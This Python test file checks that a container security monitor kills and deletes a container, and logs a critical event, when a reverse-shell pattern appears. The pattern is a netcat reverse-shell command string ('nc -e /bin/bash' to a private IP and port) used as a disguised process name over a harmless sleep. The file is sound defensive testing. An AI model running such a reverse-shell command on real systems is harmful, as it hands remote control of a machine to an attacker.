"""Test monitoring configuration options."""

import subprocess
import time

from support.monitoring import (
    coi_session_logs,
    container_absent,
    get_container_state,
    get_threat_events,
    monitored_shell,
)


def test_config_auto_kill_enabled_kills_on_critical(test_workspace, coi_binary):
    """Test that auto_kill_on_critical=true in config kills container on critical threat."""
    config = """
[network]
mode = "open"

[monitoring]
enabled = true
auto_kill_on_critical = true
poll_interval_sec = 1
file_read_threshold_mb = 500
file_read_rate_mb_per_sec = 1000
"""
    with monitored_shell(test_workspace, coi_binary, 32, config) as (container_name, _):
        # Inject critical reverse shell pattern
        subprocess.Popen(
            [
                "incus",
                "exec",
                container_name,
                "--",
                "bash",
                "-c",
                "exec -a 'nc -e /bin/bash 10.0.0.1 4444' sleep 30",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        time.sleep(5)

        # Container SHOULD be killed: config has auto_kill_on_critical=true
        killed = False
        final_state = "Unknown"
        for _ in range(35):  # a kill (stop + delete) can take ~20s on CI
            time.sleep(1)
            state = get_container_state(container_name)
            if container_absent(container_name):
                killed = True
                final_state = state
                break

        # Always print debug info for this test to help diagnose CI failures
        events = get_threat_events(container_name)
        print("\n=== DEBUG: config auto_kill test ===")
        print(f"Container killed: {killed}, Final state: {final_state}")
        print(f"Total threat events: {len(events)}")
        for event in events:
            print(
                f"- level={event.get('level')}, category={event.get('category')}, "
                f"action={event.get('action')}, title={event.get('title')}"
            )
        print("=== END DEBUG ===\n")

        # Note: "Unknown" state after injecting threat typically means the container
        # was successfully killed and cleaned up by monitoring. We already passed
        # the startup check, so we proceed with verification.

        assert killed, (
            "auto_kill_on_critical=true in config should kill (stop AND delete) the "
            f"container on a critical threat; final observed state was {final_state!r}. "
            f"Events: {get_threat_events(container_name)}{coi_session_logs(container_name)}"
        )

        # The security monitor writes to the audit log and kills the
        # container concurrently. On fast CI machines the log flush may
        # lag behind the kill by a few seconds, so retry before failing.
        critical = []
        for _ in range(15):  # Increased from 10 to 15 retries
            events = get_threat_events(container_name)
            critical = [e for e in events if e.get("level") == "critical"]
            if critical:
                break
            time.sleep(1)

        # Print final event state for debugging
        if not critical:
            events = get_threat_events(container_name)
            print("\n=== DEBUG: No CRITICAL events found after retries ===")
            print(f"Total events: {len(events)}")
            for event in events:
                print(f"- {event}")
            print("=== END DEBUG ===\n")

        assert len(critical) > 0, "Expected CRITICAL threat logged"
